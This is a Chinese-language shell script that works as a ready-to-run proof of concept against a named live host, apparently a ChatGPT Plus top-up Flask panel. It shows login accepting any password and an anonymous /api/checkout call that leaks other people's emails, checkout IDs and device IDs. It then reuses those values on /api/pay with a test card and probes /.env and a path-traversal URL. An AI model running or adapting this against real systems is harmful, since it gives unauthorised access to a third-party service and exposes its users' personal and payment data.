# card.holy-card.com（103.26.8.203，Host 头进入）「Plus 协议充值」Flask 面板
# 未授权 NDJSON 流：泄露服务端绝对路径 + 他人 checkout 残留（email / checkout_id / oai_did）
#
# 前置：
#   - 能访问 103.26.8.203:443
#   - 请求头 Host: card.holy-card.com（该子域 DNS 已删；Host 不对会落到别的 vhost）
#   - 无需登录态：needPassword=false，/api/login 对任意口令返回 {"ok":true}
#
# 环境变量：
#   H=https://103.26.8.203
#   HOSTH=card.holy-card.com

H=${H:-https://103.26.8.203}
HOSTH=${HOSTH:-card.holy-card.com}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'

SESSION='{"accessToken":"eyJhbGciOiJIUzI1NiJ9.eyJmYWtlIjp0cnVlfQ.eA","sessionToken":"fakesessiontoken001","user":{"email":"probe001@example.invalid"}}'
# 注入到 JSON body 时用 jq 生成，避免多层转义出错：
#   BODY=$(jq -nc --arg s "$SESSION" '{session:$s}')

## 0) 鉴权形同虚设的基线（任意口令）
curl -sk -N --http1.1 --noproxy '*' -m 30 \
  "$H/api/login" -H "Host: $HOSTH" -H 'Content-Type: application/json' -A "$UA" \
  --data '{"password":"wrong_probe_001"}' -w '\nHTTP=%{http_code}\n'
# 期望：HTTP=200  {"ok":true}

## 1) 建单流：绝对路径 + 他人残留 checkout
BODY=$(python3 - <<'PY'
import json
print(json.dumps({"session": json.dumps({
    "accessToken": "eyJhbGciOiJIUzI1NiJ9.eyJmYWtlIjp0cnVlfQ.eA",
    "sessionToken": "fakesessiontoken001",
    "user": {"email": "probe001@example.invalid"}
})}))
PY
)

curl -sk -N --http1.1 --noproxy '*' -m 120 \
  "$H/api/checkout" -H "Host: $HOSTH" -H 'Content-Type: application/json' -A "$UA" \
  --data "$BODY" -D checkout.hdr -o checkout.ndjson -w 'HTTP=%{http_code} CT=%{content_type} SIZE=%{size_download}\n'

grep -E '"type":"(log|done)"' checkout.ndjson | sed -n '1,40p'
# 关注点：
#   log  -> File "/root/SELF_GPT/protocol-subscribe-cloud-pack/_session_to_checkout.py", line 425
#   log  -> RuntimeError: ... (上游代理/网关错误，例如 407 Proxy Authentication Required)
#   done -> {"ok":false,"exit_code":1,"log_file":"/root/SELF_GPT/protocol-subscribe-cloud-pack/logs/checkout_YYYYMMDD_HHMMSS.log",
#            "email":"<他人邮箱>","checkout_id":"oaics_<32hex>",
#            "checkout_url":"https://chatgpt.com/checkout/openai_llc/oaics_<32hex>",
#            "oai_did":"<uuid>","kind":"oaics","processor_entity":"openai_llc"}

## 1b) 复现性判定：60s 后原样重放，对比三元组是否恒定
sleep 60
curl -sk -N --http1.1 --noproxy '*' -m 120 \
  "$H/api/checkout" -H "Host: $HOSTH" -H 'Content-Type: application/json' -A "$UA" \
  --data "$BODY" -o checkout2.ndjson -w 'HTTP=%{http_code}\n'
for f in checkout.ndjson checkout2.ndjson; do
  echo "== $f"; grep -o '"email":"[^"]*"\|"checkout_id":"[^"]*"\|"oai_did":"[^"]*"' "$f" | tail -3
done
# email / checkout_id / oai_did 两次完全一致 ⇒ 来自服务端共享结果状态（他人最近一次真实建单），
# 仅 log_file 时间戳变化。

## 2) 支付入口：同样匿名可达，泄露另一支脚本路径（commit=false = dry-run，不扣款）
CID=$(grep -o '"checkout_id":"[^"]*"' checkout.ndjson | tail -1 | cut -d'"' -f4)
DID=$(grep -o '"oai_did":"[^"]*"' checkout.ndjson | tail -1 | cut -d'"' -f4)
PAYBODY=$(python3 - "$SESSION" "$CID" "$DID" <<'PY'
import json,sys
sess,cid,did = sys.argv[1],sys.argv[2],sys.argv[3]
print(json.dumps({"session":sess,"checkout":cid,
                  "card":"4361000000000002 07/29 116","oai_did":did,"commit":False}))
PY
)
curl -sk -N --http1.1 --noproxy '*' -m 120 \
  "$H/api/pay" -H "Host: $HOSTH" -H 'Content-Type: application/json' -A "$UA" \
  --data "$PAYBODY" -o pay.ndjson -w 'HTTP=%{http_code} CT=%{content_type}\n'
grep -E '"type":"(log|done)"' pay.ndjson | tail -20
# 关注点：log 中 "<部署路径>/_blog_tool_flow.py", line 754/837；
#         done 中 log_file=.../logs/pay_YYYYMMDD_HHMMSS.log、cancel_ok、will_renew、active_until、plan_type

## 3) 阴性对照（说明只是路径泄露，不可直读）
for p in /logs/ /app.py /.env /static/../logs/ /logs/checkout_20260101_000000.log; do
  printf '%-42s ' "$p"
  curl -sk -o /dev/null --http1.1 --noproxy '*' -m 15 -H "Host: $HOSTH" -w '%{http_code} %{size_download}\n' "$H$p"
done
# 期望全部 404（Werkzeug 默认页）⇒ 泄露范围限于异常栈里的路径字符串与 done 字段